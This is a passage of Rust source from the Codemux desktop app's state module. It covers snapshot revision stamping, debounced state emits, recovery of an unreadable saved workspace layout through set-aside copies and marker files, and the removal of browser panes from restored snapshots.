        PaneNodeSnapshot::Split { children, .. } => {
            for child in children {
                collect_agent_chat_threads_from_tree(child, out);
            }
        }
    }
}

fn collect_browser_ids_from_tree(node: &PaneNodeSnapshot, out: &mut Vec<BrowserId>) {
    match node {
        PaneNodeSnapshot::Browser { browser_id, .. } => out.push(browser_id.clone()),
        PaneNodeSnapshot::Terminal { .. } | PaneNodeSnapshot::AgentChat { .. } => {}
        PaneNodeSnapshot::Split { children, .. } => {
            for child in children {
                collect_browser_ids_from_tree(child, out);
            }
        }
    }
}

/// Emit counter behind [`AppStateSnapshot::snapshot_revision`]. Process-wide
/// and never reset, so a revision the renderer has already applied can only
/// be older than one it has not.
///
/// "Process-wide" is the whole caveat: it starts at 0 on every launch. A
/// renderer that outlives the backend — i.e. any web-remote browser, since the
/// desktop webview dies with the process — keeps a `lastSeenRevision` from the
/// PREVIOUS process, and after a restart every snapshot, delta and heartbeat
/// carries a number below it. The revision guards then discard all of them and
/// the page sits frozen until the new counter climbs past the old one. That is
/// what [`instance_token`] fixes: a revision is only comparable within the
/// instance that stamped it.
static SNAPSHOT_REVISION: AtomicU64 = AtomicU64::new(0);

/// Identifies THIS backend process, stamped alongside every revision.
///
/// The renderer treats a change of token as "the counter restarted": it drops
/// its revision baseline to zero, discards any buffered deltas awaiting a
/// revision that will never arrive, and takes the accompanying snapshot as a
/// fresh one. An opaque value is enough — the token is only ever compared for
/// equality, never ordered — because messages from a dead process cannot
/// arrive after the reconnect (they rode a socket that died with it).
fn instance_token() -> &'static str {
    static TOKEN: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    TOKEN.get_or_init(|| {
        // Start time + address entropy: unique per process without pulling in
        // a UUID dependency, and never compared for order, so a clock that
        // steps backwards is harmless here.
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        let entropy = &TOKEN as *const _ as usize;
        format!("{nanos:x}-{entropy:x}")
    })
}

/// Consume the next revision. Only ever called while the state mutex is held
/// (see [`AppStateStore::stamped_snapshot`] and the `*_delta` writers), so the
/// revision order matches the order the mutations were applied in.
///
/// Every consumed revision MUST be emitted — as a snapshot or as a delta.
/// The renderer treats a non-contiguous delta revision as a dropped message
/// and resyncs, so a stamp that never reaches it costs a full snapshot fetch.
fn next_revision() -> u64 {
    SNAPSHOT_REVISION.fetch_add(1, Ordering::Relaxed) + 1
}

/// The last revision handed out. Read-only — used by the heartbeat.
fn current_revision() -> u64 {
    SNAPSHOT_REVISION.load(Ordering::Relaxed)
}

/// Emit the current revision counter without building a snapshot. The renderer
/// compares it against the highest revision it applied and resyncs when it is
/// behind, which recovers an emit that was *stamped but lost in delivery*.
///
/// It cannot recover a mutation that never stamped a revision: such a write
/// leaves the counter where it was, so the heartbeat reports a number the
/// renderer already has and nothing resyncs. Every mutation worth rendering
/// still has to emit — as a snapshot or as a delta.
pub fn emit_app_state_revision<R: tauri::Runtime>(app: &AppHandle<R>) {
    let payload = RevisionHeartbeat {
        revision: current_revision(),
        instance: instance_token().to_string(),
    };
    if let Err(error) = app.emit(APP_STATE_REVISION_EVENT, payload) {
        eprintln!("[codemux::state] Failed to emit revision heartbeat: {error}");
    }
}

/// Ship one domain delta. The mutation that produced it already consumed the
/// revision under the state lock — see [`AppStateStore::mutate_with_delta`].
pub fn emit_app_state_delta<R: tauri::Runtime>(app: &AppHandle<R>, delta: RevisionedDelta) {
    if let Err(error) = app.emit(APP_STATE_DELTA_EVENT, delta) {
        eprintln!("[codemux::state] Failed to emit app state delta: {error}");
    }
    // A delta mutated persisted state without building a snapshot, so the
    // disk write has to be scheduled separately. Lazily: the debouncer clones
    // the store once at flush time instead of once per delta.
    schedule_persist_current(app);
}

/// Ship the delta produced by [`AppStateStore::activate_workspace_delta`].
///
/// Activation used to go through [`emit_app_state`], whose full snapshot did
/// two jobs beyond rendering: it queued the active id on the ordered
/// selection-persistence stream and scheduled the debounced layout persist.
/// A delta emit must keep both, or a switch made through this path would be
/// forgotten at restart. The selection is queued with the delta's own
/// revision so it orders correctly against any snapshot emit racing it —
/// the same counter, the same comparison `active_workspace_persistence`
/// already makes.
pub fn emit_activation_delta<R: tauri::Runtime>(app: &AppHandle<R>, delta: RevisionedDelta) {
    if let AppStateDelta::ActiveWorkspace { workspace_id, .. } = &delta.delta {
        crate::active_workspace_persistence::schedule(app, workspace_id, delta.revision);
    } else {
        debug_assert!(false, "emit_activation_delta called with a non-activation delta");
    }
    emit_app_state_delta(app, delta);
}

pub fn emit_app_state<R: tauri::Runtime>(app: &AppHandle<R>) {
    let state: State<'_, AppStateStore> = app.state();
    // The deep clone and the serialise are separate costs that scale with
    // different things (workspace/pane count vs total payload bytes), so the
    // Phase 0 harness reports them apart — one opaque emit number cannot say
    // which of the two to attack.
    let snapshot_started = std::time::Instant::now();
    let snapshot = state.stamped_snapshot();
    let snapshot_ms = snapshot_started.elapsed().as_secs_f64() * 1000.0;
    crate::diagnostics::record_perf_timing(
        "state.snapshot-clone",
        snapshot_started.elapsed(),
    );
    let workspace_count = snapshot.workspaces.len();
    let serialize_started = std::time::Instant::now();
    if let Err(error) = app.emit("app-state-changed", &snapshot) {
        eprintln!("[codemux::state] Failed to emit app state: {error}");
    }
    crate::active_workspace_persistence::schedule(
        app,
        &snapshot.active_workspace_id.0,
        snapshot.snapshot_revision,
    );
    let serialize_ms = serialize_started.elapsed().as_secs_f64() * 1000.0;
    crate::diagnostics::record_perf_timing(
        "state.snapshot-emit",
        serialize_started.elapsed(),
    );
    if snapshot_ms + serialize_ms > 8.0 {
        eprintln!(
            "[codemux::perf::emit] snapshot={snapshot_ms:.1}ms \
             serialize={serialize_ms:.1}ms workspaces={workspace_count}"
        );
    }
    // Persist asynchronously with debounce — rapid consecutive calls (e.g.
    // swap + multiple resize events) collapse into a single disk write.
    #[cfg(test)]
    EMIT_PERSIST_TEST_HOOK.with(|hook| {
        if let Some(pause) = hook.borrow_mut().take() {
            pause();
        }
    });
    schedule_persist_current(app);
}

#[cfg(test)]
thread_local! {
    static EMIT_PERSIST_TEST_HOOK: std::cell::RefCell<Option<Box<dyn FnOnce()>>> = std::cell::RefCell::new(None);
}

/// Coalesce many emits into one. The first call schedules a worker
/// thread that sleeps `EMIT_COALESCE_MS` then invokes
/// `emit_app_state` with the *current* AppStateStore — so any state
/// mutations that happen during the window are picked up by the
/// single eventual emit. Subsequent calls during the window are
/// no-ops at the emit boundary; the snapshot is read fresh from the
/// store at flush time, not from any cached value.
///
/// Use this for high-frequency background sources (5 s git poll, PR /
/// port refresh, agent runtime hooks, control protocol bookkeeping)
/// where multiple emits can pile up within a single frame and the
/// frontend would otherwise pay the JSON-serialise cost N times for
/// what coalesces into one re-render anyway (the renderer already
/// debounces 16 ms in `use-app-state.ts`).
///
/// Do NOT use for user-action paths (split, swap, activate, tab
/// switch, command palette) — those should fire `emit_app_state`
/// directly so the UI updates without any added latency.
///
/// Mirrors the `PersistDebouncer` shape but with a 16 ms quiet
/// window (one frame) and an emit instead of a disk write. Stores
/// the latest AppHandle clone so the worker can call back into the
/// Tauri runtime once the timer elapses.
pub fn schedule_emit_app_state<R: tauri::Runtime>(app: &AppHandle<R>) {
    emit_debouncer().schedule(app);
}

const EMIT_COALESCE_MS: u64 = 16;

/// The process-wide [`EmitDebouncer`] lives in a `static`, which cannot be
/// generic over the Tauri runtime `R`. To stay runtime-agnostic we type-erase
/// the stashed handle into a boxed `emit` closure that captures the concrete
/// `AppHandle<R>` — a single runtime is live per process, so the closure is
/// monomorphised at the (generic) `schedule` call site and the static stays
/// non-generic.
type PendingEmit = Box<dyn Fn() + Send + 'static>;

struct EmitDebouncer {
    pending: Arc<AtomicBool>,
    app: Arc<Mutex<Option<PendingEmit>>>,
}

impl EmitDebouncer {
    fn new() -> Self {
        Self {
            pending: Arc::new(AtomicBool::new(false)),
            app: Arc::new(Mutex::new(None)),
        }
    }

    /// Stash the AppHandle (always overwriting — the latest clone is
    /// what the worker will use) and, if no worker is in flight,
    /// spawn one that sleeps then emits.
    fn schedule<R: tauri::Runtime>(&self, app: &AppHandle<R>) {
        {
            let app = app.clone();
            let mut guard = self.app.lock().unwrap();
            *guard = Some(Box::new(move || emit_app_state(&app)));
        }

        // If a worker is already counting down, nothing more to do.
        // It will pick up the latest `app` reference at flush time.
        if self.pending.swap(true, Ordering::AcqRel) {
            return;
        }

        let pending = Arc::clone(&self.pending);
        let app_slot = Arc::clone(&self.app);

        std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(EMIT_COALESCE_MS));

            // Take the AppHandle and clear the pending flag while
            // still holding the mutex. This ensures no second worker
            // can slip through the pending.swap guard between the
            // flag clear and the emit. Any schedule() arriving AFTER
            // this point spawns a fresh worker for the next window.
            let emit = {
                let mut guard = app_slot.lock().unwrap();
                pending.store(false, Ordering::Release);
                guard.take()
            };

            if let Some(emit) = emit {
                emit();
            }
        });
    }
}

static EMIT_DEBOUNCER: std::sync::OnceLock<EmitDebouncer> = std::sync::OnceLock::new();

fn emit_debouncer() -> &'static EmitDebouncer {
    EMIT_DEBOUNCER.get_or_init(EmitDebouncer::new)
}

pub fn load_persisted_state() -> Option<AppStateSnapshot> {
    match load_persisted_layout() {
        PersistedLayout::Loaded(snapshot) => Some(*snapshot),
        PersistedLayout::Missing | PersistedLayout::Unreadable { .. } => None,
    }
}

/// What startup found where the layout is saved.
pub enum PersistedLayout {
    /// No layout yet: a first launch.
    Missing,
    Loaded(Box<AppStateSnapshot>),
    /// A layout exists but could not be read — a newer build's format after
    /// a downgrade, a hand edit, disk damage. See [`open_layout`] for
    /// how it is preserved, and [`layout_recovery_pending`].
    Unreadable {
        /// Whether a copy was set aside where no save can replace it.
        preserved: bool,
    },
}

// Pinned by the layout owner before any writer starts. A repair can arrive
// between any two filesystem operations during the rest of this process.
static RECOVERY_SAVE_BASE: Mutex<Option<String>> = Mutex::new(None);
static LAYOUT_SAVES_BLOCKED: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// A saved recovery layout remains restorable across ordinary primary saves.
/// Pin its resource IDs at startup; deleting the copy while stopped releases
/// them on the next boot. Older recovery-saved files use the same naming scheme.
#[derive(Default)]
pub(crate) struct RetainedLayouts {
    workspaces: HashMap<String, HashSet<String>>,
    panes: HashSet<String>,
    tabs: HashSet<(String, String)>,
    archives: HashSet<String>,
    pub(crate) checkout_paths: HashSet<PathBuf>,
    pub(crate) unreadable: bool,
}

impl RetainedLayouts {
    fn read(path: &Path) -> Self {
        let mut retained = Self::default();
        let Some(name) = path.file_name() else { return Self { unreadable: true, ..retained } };
        let prefix = format!("{}.recovery-saved-", name.to_string_lossy());
        let directory = path.parent().filter(|p| !p.as_os_str().is_empty()).unwrap_or(Path::new("."));
        let entries = match fs::read_dir(directory) {
            Ok(entries) => entries,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return retained,
            Err(_) => return Self { unreadable: true, ..retained },
        };
        for entry in entries {
            let Ok(entry) = entry else { retained.unreadable = true; continue };
            let name = entry.file_name();
            let Some(id) = name.to_str().and_then(|n| n.strip_prefix(&prefix)).and_then(|n| n.strip_suffix(".json")) else {
                continue;
            };
            if uuid::Uuid::parse_str(id).is_err() { continue; }
            if !entry.file_type().is_ok_and(|kind| kind.is_file()) {
                retained.unreadable = true;
                continue;
            }
            match read_layout::<AppStateSnapshot>(&entry.path()) {
                Ok(Some((snapshot, _))) => {
                    retained.checkout_paths.extend(crate::worktree_cleanup::live_paths(&snapshot));
                    retained.archives.extend(snapshot.archived_workspaces.into_iter().map(|entry| entry.archive_id));
                    for mut workspace in snapshot.workspaces {
                        workspace.migrate_legacy_tab();
                        for surface in &workspace.surfaces {
                            retained.panes.extend(collect_pane_ids_from_node(&surface.root));
                        }
                        retained.tabs.extend(workspace.tabs.into_iter()
                            .map(|tab| (workspace.workspace_id.0.clone(), tab.tab_id)));
                        retained.workspaces.entry(workspace.workspace_id.0).or_default()
                            .extend(collect_terminal_sessions(&workspace.surfaces));
                    }
                }
                Ok(None) => {}
                Err(_) => retained.unreadable = true,
            }
        }
        retained
    }

    pub(crate) fn is_empty(&self) -> bool {
        !self.unreadable && self.workspaces.is_empty()
    }

    pub(crate) fn protects(&self, workspace_id: &str) -> bool {
        self.unreadable || self.workspaces.contains_key(workspace_id)
    }

    pub(crate) fn references_archive(&self, entry: &ArchivedWorkspaceSnapshot) -> bool {
        self.protects(&entry.workspace_id) || self.archives.contains(&entry.archive_id)
    }

    pub(crate) fn references_close(&self, intent: &LayoutCloseIntent) -> bool {
        self.unreadable || match intent {
            LayoutCloseIntent::Pane(id) => self.panes.contains(id),
            LayoutCloseIntent::Tab { workspace_id, tab_id } =>
                self.tabs.contains(&(workspace_id.clone(), tab_id.clone())),
            LayoutCloseIntent::Session { workspace_id, session_id } =>
                self.workspaces.get(workspace_id).is_some_and(|sessions| sessions.contains(session_id)),
            LayoutCloseIntent::Workspace(id) => self.protects(id),
            LayoutCloseIntent::ConsumedArchive { workspace_id, archive_id } =>
                self.protects(workspace_id) || self.archives.contains(archive_id),
            LayoutCloseIntent::Archive(archive) => self.references_archive(&archive.entry),
        }
    }

    #[cfg(unix)]
    pub(crate) fn terminal_owners(
        &self,
        replacements: &[crate::database::daemon_closes::PendingTerminalReplacement],
    ) -> HashSet<(String, String)> {
        let mut owners: HashSet<_> = self.workspaces.iter().flat_map(|(workspace, sessions)|
            sessions.iter().map(|id| (workspace.clone(), id.clone()))
        ).collect();
        // The journal returns predecessors before their successors.
        for replacement in replacements {
            if owners.contains(&(replacement.workspace_id.clone(), replacement.old_session_id.clone())) {
                owners.insert((replacement.workspace_id.clone(), replacement.replacement_session_id()));
            }
        }
        owners
    }
}

static RETAINED_LAYOUTS: std::sync::LazyLock<Mutex<Arc<RetainedLayouts>>> =
    std::sync::LazyLock::new(Default::default);

pub(crate) fn retained_layouts() -> Arc<RetainedLayouts> {
    RETAINED_LAYOUTS.lock().unwrap().clone()
}

#[cfg(test)]
thread_local! {
    /// Test overrides for the two process-wide flags, per test thread.
    pub(crate) static TEST_RECOVERY_PENDING: std::cell::Cell<Option<bool>> = const { std::cell::Cell::new(None) };
    static TEST_SAVES_BLOCKED: std::cell::Cell<Option<bool>> = const { std::cell::Cell::new(None) };
}

/// Whether a saved layout that could not be read is still waiting to be
/// restored or discarded at startup. A running recovery owner always saves
/// separately, even after a backup is renamed or removed. Until restart,
/// workspaces missing from the layout are missing, not closed: nothing tied
/// to them (their scrollback, their synced rows) may be cleaned up.
pub fn layout_recovery_pending() -> bool {
    #[cfg(test)]
    if let Some(pending) = TEST_RECOVERY_PENDING.with(std::cell::Cell::get) {
        return pending;
    }
    RECOVERY_SAVE_BASE.lock().unwrap().is_some()
}

/// Whether saving the layout is paused, because an unreadable layout could
/// not be set aside and `layout.json` still holds its only copy.
fn layout_saves_blocked() -> bool {
    #[cfg(test)]
    if let Some(blocked) = TEST_SAVES_BLOCKED.with(std::cell::Cell::get) {
        return blocked;
    }
    LAYOUT_SAVES_BLOCKED.load(std::sync::atomic::Ordering::Relaxed)
}

pub fn load_persisted_layout() -> PersistedLayout {
    // MoveFileExW can reject replacement even during a brief read of the old
    // destination. Serialize in-process readers with ordinary and deferred saves.
    #[cfg(windows)]
    let _read_guard = persist_debouncer().write_lock.lock().unwrap();
    let Some(path) = persisted_layout_path() else {
        return PersistedLayout::Missing;
    };
    let base = RECOVERY_SAVE_BASE.lock().unwrap().clone();
    if let Some(base) = base {
        match read_layout::<RecoverySnapshot<Box<AppStateSnapshot>>>(&recovery_session_path(&path)) {
            Ok(Some((saved, _))) if saved.recovery_base == base => return PersistedLayout::Loaded(saved.snapshot),
            Err(_) => return PersistedLayout::Unreadable { preserved: false },
            _ => {}
        }
    }
    match read_layout(&path) {
        Ok(Some((snapshot, _))) => PersistedLayout::Loaded(snapshot),
        Ok(None) => PersistedLayout::Missing,
        Err(_) => PersistedLayout::Unreadable { preserved: false },
    }
}

/// Called by the layout owner before startup can open any persistent stores.
pub(crate) fn load_persisted_state_checked() -> Result<Option<AppStateSnapshot>, String> {
    let path = persisted_layout_path().ok_or("No config directory for workspace layout")?;
    let (snapshot, base) = open_layout(&path).inspect_err(|_| {
        LAYOUT_SAVES_BLOCKED.store(true, Ordering::Relaxed);
    })?;
    *RETAINED_LAYOUTS.lock().unwrap() = Arc::new(RetainedLayouts::read(&path));
    *RECOVERY_SAVE_BASE.lock().unwrap() = base;
    Ok(snapshot)
}

fn recovery_session_path(path: &Path) -> PathBuf {
    let mut name = path.as_os_str().to_owned();
    name.push(".recovery-session");
    PathBuf::from(name)
}

#[derive(Serialize, Deserialize)]
struct RecoverySnapshot<T> {
    recovery_base: String,
    // A user can restore a repaired recovery snapshot as an ordinary layout.
    #[serde(flatten)]
    snapshot: T,
}

// Only an absent entry is missing. A dangling symlink is someone's layout.
fn open_layout_file(path: &Path) -> std::io::Result<Option<fs::File>> {
    match fs::File::open(path) {
        Ok(file) => Ok(Some(file)),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound
            && fs::symlink_metadata(path).is_err_and(|e| e.kind() == std::io::ErrorKind::NotFound) => Ok(None),
        Err(error) => Err(error),
    }
}

struct LayoutSource {
    id: std::io::Result<(u64, u128)>,
    bytes: Vec<u8>,
}

fn read_layout_file<T: serde::de::DeserializeOwned>(mut file: fs::File) -> Result<(T, Vec<u8>), String> {
    use std::io::Read;
    let mut bytes = Vec::new();
    file.read_to_end(&mut bytes).map_err(|e| e.to_string())?;
    // Windows cannot replace the destination while this reader still owns it.
    drop(file);
    let snapshot = serde_json::from_slice(&bytes).map_err(|e| e.to_string())?;
    Ok((snapshot, bytes))
}

fn read_layout<T: serde::de::DeserializeOwned>(path: &Path) -> Result<Option<(T, Vec<u8>)>, String> {
    open_layout_file(path).map_err(|e| e.to_string())?.map(read_layout_file).transpose()
}

// Take the identity and bytes from the same open file, even across an external
// rename. An identity error matters only when comparing a readable primary to
// a recovery session; it must never quarantine an otherwise valid layout.
fn read_primary_layout(path: &Path) -> Result<Option<(AppStateSnapshot, LayoutSource)>, String> {
    let Some(file) = open_layout_file(path).map_err(|e| e.to_string())? else { return Ok(None) };
    #[cfg(unix)]
    let id = {
        use std::os::unix::fs::MetadataExt;
        file.metadata().map(|m| (m.dev(), u128::from(m.ino())))
    };
    #[cfg(windows)]
    let id = crate::windows_file_id::file_id(&file);
    let (snapshot, bytes) = read_layout_file(file)?;
    Ok(Some((snapshot, LayoutSource { id, bytes })))
}

fn recovery_base(listed: &str, primary: Option<LayoutSource>) -> std::io::Result<String> {
    use sha2::{Digest, Sha256};
    // The first backup names this recovery across later set-asides. Older
    // releases saved a fallback at the primary path. A replacement there,
    // even a byte-identical one, or an in-place repair takes precedence.
    let mut hash = Sha256::new();
    hash.update(listed.lines().next().unwrap_or_default().as_bytes());
    hash.update([0]);
    if let Some(source) = primary {
        let (volume, id) = source.id?;
        hash.update(volume.to_le_bytes());
        hash.update(id.to_le_bytes());
        hash.update(source.bytes);
    }
    Ok(format!("{:x}", hash.finalize()))
}

fn open_layout(path: &Path) -> Result<(Option<AppStateSnapshot>, Option<String>), String> {
    let marker = recovery_marker(path);
    let read_marker = || open_layout_file(&marker)
        .and_then(|file| file.map(std::io::read_to_string).transpose())
        .map_err(|error| format!("Could not read layout recovery marker {}: {error}", marker.display()));
    let mut listed = read_marker()?;
    let required_marker = || read_marker()?.ok_or_else(|| "Layout recovery marker disappeared during startup".to_string());
    // Observe the backups BEFORE reading the primary. If a concurrent restore
    // moved the last backup, either this owner stays on the separate path or
    // the subsequent read sees the restored primary.
    let mut pending = listed.as_ref().is_some_and(|names| backups_pending(path, names));
    let session = recovery_session_path(path);
    let (mut snapshot, primary_source) = match read_primary_layout(path) {
        Ok(Some((snapshot, source))) => (Some(snapshot), Some(source)),
        Ok(None) => (None, None),
        Err(error) => {
            preserve_unreadable_layout(path, path, &error)?;
            listed = Some(required_marker()?);
            pending = true;
            (None, None)
        }
    };
    let Some(names) = listed else { return Ok((snapshot, None)) };
    let primary_missing = primary_source.is_none();
    let base = recovery_base(&names, primary_source)
        .map_err(|e| format!("Could not identify the primary layout {}: {e}", path.display()))?;
    match read_layout::<RecoverySnapshot<AppStateSnapshot>>(&session) {
        Ok(Some((mut saved, _))) if saved.recovery_base == base || primary_missing => {
            if pending && saved.recovery_base != base {
                // Quarantining another primary (including on the previous boot)
                // left this session as the only readable layout. Bind it to the
                // absent primary before any reader or writer uses the new base.
                saved.recovery_base.clone_from(&base);
                write_layout_to(&session, &saved)?;
            }
            if !pending {
                // Discarding the last backup adopts the session. Keep the
                // marker until its snapshot is durable, including on retry.
                save_layout_to(path, &saved.snapshot)?;
            }
            snapshot = Some(saved.snapshot);
        }
        Ok(Some((_, bytes))) => {
            // The repair owns the primary. Keep the exact session bytes,
            // including unknown fields, before another save can reuse its path.
            let aside = path.with_added_extension(format!("recovery-saved-{}.json", uuid::Uuid::now_v7()));
            write_layout_bytes(&aside, &bytes)?;
            fs::remove_file(&session).map_err(|e| format!("Could not retire saved recovery session: {e}"))?;
            let message = format!("Using repaired layout {}. Work saved during recovery is in {}. \
                To restore it, stop the backend and copy that file over the layout. Delete the saved copy when you no longer need it.", path.display(), aside.display());
            if log::log_enabled!(log::Level::Warn) {
                log::warn!("{message}");
            } else {
                crate::diagnostics::stderr_line(&message);
            }
        }
        Ok(None) => {}
        Err(error) => {
            preserve_unreadable_layout(&session, path, &error)?;
            pending = true;
        }
    }
    if pending {
        Ok((snapshot, Some(base)))
    } else {
        // The selected primary is durable. Retire the session first so a
        // crash cannot leave it unmarked for an unrelated future recovery.
        match fs::remove_file(session) {
            Ok(()) => {}
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(e) => return Err(format!("Could not retire layout recovery session: {e}")),
        }
        fs::remove_file(marker).map_err(|e| format!("Could not retire layout recovery marker: {e}"))?;
        Ok((snapshot, None))
    }
}

/// The marker recording that the layout at `path` was set aside.
fn recovery_marker(path: &Path) -> PathBuf {
    let mut marker = path.as_os_str().to_owned();
    marker.push(".recovery-pending");
    PathBuf::from(marker)
}

/// Whether the layout at `path` has a set-aside copy still waiting. The
/// marker lists every copy set aside, one name per line; recovery is over
/// only once all of them are gone — renamed back over `layout.json` to
/// restore one, or deleted to discard it. Anything that cannot be checked
/// counts as still waiting: only "not found" means gone.
#[cfg(test)]
fn recovery_pending_at(path: &Path) -> bool {
    match fs::read_to_string(recovery_marker(path)) {
        Ok(listed) => backups_pending(path, &listed),
        Err(error) => error.kind() != std::io::ErrorKind::NotFound,
    }
}

fn backups_pending(path: &Path, listed: &str) -> bool {
    let Some(dir) = path.parent() else {
        return true;
    };
    let file_name = path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    listed.lines().map(str::trim).filter(|n| !n.is_empty()).any(|name| {
        // A torn or unrecognised name cannot vouch that its copy is gone.
        !is_aside_name(&file_name, name)
            || !fs::symlink_metadata(dir.join(name)).is_err_and(|e| e.kind() == std::io::ErrorKind::NotFound)
    })
}

/// Preserve the layout at `path` as `aside`, never replacing anything
/// already there, and durably — see [`move_no_clobber_durably`]. Where the
/// entry cannot be moved, its bytes are copied into a new file instead.
fn set_aside(path: &Path, aside: &Path) -> bool {
    if move_no_clobber_durably(path, aside).is_ok() {
        return true;
    }
    // Where the entry cannot be moved, copy its bytes into a new file and
    // move that into place the same way.
    let Some(dir) = aside.parent() else {
        return false;
    };
    let Ok(mut source) = fs::File::open(path) else {
        return false;
    };
    let Ok(mut copy) = tempfile::NamedTempFile::new_in(dir) else {
        return false;
    };
    if std::io::copy(&mut source, &mut copy).is_err() || copy.as_file().sync_all().is_err() {
        return false;
    }
    let copy = copy.into_temp_path();
    move_no_clobber_durably(&copy, aside).is_ok()
}

/// Whether `name` is a set-aside name for `file_name` exactly as
/// [`preserve_unreadable_layout`] makes them: `<file>.unreadable-<millis>-<8 hex>`.
fn is_aside_name(file_name: &str, name: &str) -> bool {
    let Some(rest) = name.strip_prefix(file_name).and_then(|r| r.strip_prefix(".unreadable-")) else {
        return false;
    };
    let Some((millis, suffix)) = rest.split_once('-') else {
        return false;
    };
    !millis.is_empty()
        && millis.bytes().all(|b| b.is_ascii_digit())
        && suffix.len() == 8
        && suffix.bytes().all(|b| b.is_ascii_hexdigit())
}

/// Add `aside_name` to the recovery marker beside `path`, keeping every
/// copy already listed. The whole marker is rewritten in a temporary file
/// beside it and moved into place, so it is never left half-written.
fn add_to_recovery_marker(path: &Path, aside_name: &str) -> std::io::Result<()> {
    use std::io::Write;
    let marker = recovery_marker(path);
    let mut listed = match fs::read_to_string(&marker) {
        Ok(listed) => listed,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(error) => return Err(error),
    };
    // Whatever an earlier write left — even a torn last line — stays on a
    // line of its own.
    if !listed.is_empty() && !listed.ends_with('\n') {
        listed.push('\n');
    }
    listed.push_str(aside_name);
    listed.push('\n');
    let dir = marker.parent().ok_or_else(|| std::io::Error::other("no folder for the recovery marker"))?;
    let mut replacement = tempfile::NamedTempFile::new_in(dir)?;
    replacement.write_all(listed.as_bytes())?;
    replacement.as_file().sync_all()?;
    // Durable before the layout is touched: a crash must not leave a set-aside
    // copy that no marker remembers.
    publish_durably(replacement, &marker).map_err(std::io::Error::other)
}

#[cfg(test)]
fn load_layout_from(path: &Path) -> PersistedLayout {
    match open_layout(path) {
        Ok((Some(snapshot), _)) => PersistedLayout::Loaded(Box::new(snapshot)),
        Ok((None, None)) => PersistedLayout::Missing,
        Ok((None, Some(_))) => PersistedLayout::Unreadable { preserved: true },
        Err(_) => PersistedLayout::Unreadable { preserved: false },
    }
}

/// Preserve an unreadable primary or session before admitting any writes.
/// Every copy is listed in the primary layout's marker and can be restored
/// to its primary path.
fn preserve_unreadable_layout(source: &Path, path: &Path, error: &str) -> Result<(), String> {
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis())
        .unwrap_or(0);
    let mut aside = path.as_os_str().to_owned();
    aside.push(format!(".unreadable-{stamp}-{:08x}", rand::random::<u32>()));
    let aside = PathBuf::from(aside);
    let aside_name = aside.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    // The marker goes first: if it cannot be written, nothing else is
    // trusted to remember the copy, and `layout.json` stays as it is. Copies
    // set aside earlier stay listed.
    let marked = add_to_recovery_marker(path, &aside_name).is_ok();
    let kept = marked && set_aside(source, &aside);
    let message = if kept {
        format!(
            "Could not read the saved layout ({error}); kept it as {} and started without it. \
             Stop the Codemux backend before repairing and renaming it to {}, or deleting it to discard it. Then restart Codemux.",
            aside.display(),
            path.display()
        )
    } else {
        format!(
            "Could not read the saved layout at {} ({error}), nor set it aside; \
             layout saving is paused for this run so it is not overwritten",
            source.display()
        )
    };
    // Startup can inspect the layout before the Tauri logging plugin is installed.
    if log::log_enabled!(log::Level::Error) {
        log::error!("{message}");
    } else {
        crate::diagnostics::stderr_line(&message);
    }
    if kept { Ok(()) } else { Err(format!("Could not preserve unreadable workspace layout at {}", source.display())) }
}

/// Remove all browser panes and browser sessions from a snapshot.
/// Browser panes are live streaming connections — there is nothing to restore
/// after restart. Stale browser panes cause white-screen bugs because they
/// start a daemon with the wrong session name.
pub fn strip_browser_panes_from_snapshot(mut snapshot: AppStateSnapshot) -> AppStateSnapshot {
    snapshot.browser_sessions.clear();

    for workspace in &mut snapshot.workspaces {
        // Remove browser pane nodes from all surface trees.
        for surface in &mut workspace.surfaces {
            if let Some(cleaned) = remove_browser_nodes(&surface.root) {
                surface.root = cleaned;
            }
            // else: entire tree was browser-only — leave it as-is;
            // workspace startup will recreate the surface layout.

            // If active pane was a browser, reset to first remaining pane.
            if !pane_exists_in_node(&surface.root, &surface.active_pane_id.0) {
                surface.active_pane_id = pane_id_from_node(&surface.root);
            }
        }

        // Remove browser tabs and their orphaned surfaces.
        let browser_surface_ids: std::collections::HashSet<String> = workspace
            .tabs
            .iter()
            .filter(|t| t.kind == TabKind::Browser)
            .filter_map(|t| t.surface_id.as_ref().map(|s| s.0.clone()))
            .collect();
        workspace.tabs.retain(|t| t.kind != TabKind::Browser);
        workspace
            .surfaces
            .retain(|s| !browser_surface_ids.contains(&s.surface_id.0));

        // If active tab was removed, fall back to the first remaining tab.
        if !workspace.tabs.iter().any(|t| t.tab_id == workspace.active_tab_id) {
            if let Some(first) = workspace.tabs.first() {
                workspace.active_tab_id = first.tab_id.clone();
                if let Some(sid) = &first.surface_id {
                    workspace.active_surface_id = sid.clone();
                }
            }
        }
    }

    snapshot
}

/// Recursively remove Browser leaf nodes from a pane tree, collapsing splits.
/// Returns None when the entire subtree consisted only of browser panes.
fn remove_browser_nodes(node: &PaneNodeSnapshot) -> Option<PaneNodeSnapshot> {
    match node {
        PaneNodeSnapshot::Browser { .. } => None,
        PaneNodeSnapshot::Terminal { .. } | PaneNodeSnapshot::AgentChat { .. } => {
            Some(node.clone())
        }
        PaneNodeSnapshot::Split {
            pane_id,
            direction,
            child_sizes,
            children,
        } => {
            let mut remaining: Vec<PaneNodeSnapshot> = Vec::new();
            let mut kept: Vec<usize> = Vec::new();
            for (i, child) in children.iter().enumerate() {
                if let Some(new_child) = remove_browser_nodes(child) {
                    remaining.push(new_child);
                    kept.push(i);
                }
            }
            match remaining.len() {
                0 => None,
                1 => remaining.into_iter().next(),
                _ => Some(PaneNodeSnapshot::Split {
                    pane_id: pane_id.clone(),
                    direction: direction.clone(),
                    child_sizes: retained_sizes(child_sizes, &kept),
                    children: remaining,
                }),
            }
        }
    }
}

/// Locate an `AgentChat` leaf by pane id and return its bound thread
/// id (inner `Option<String>` is the field itself; the outer `Option`
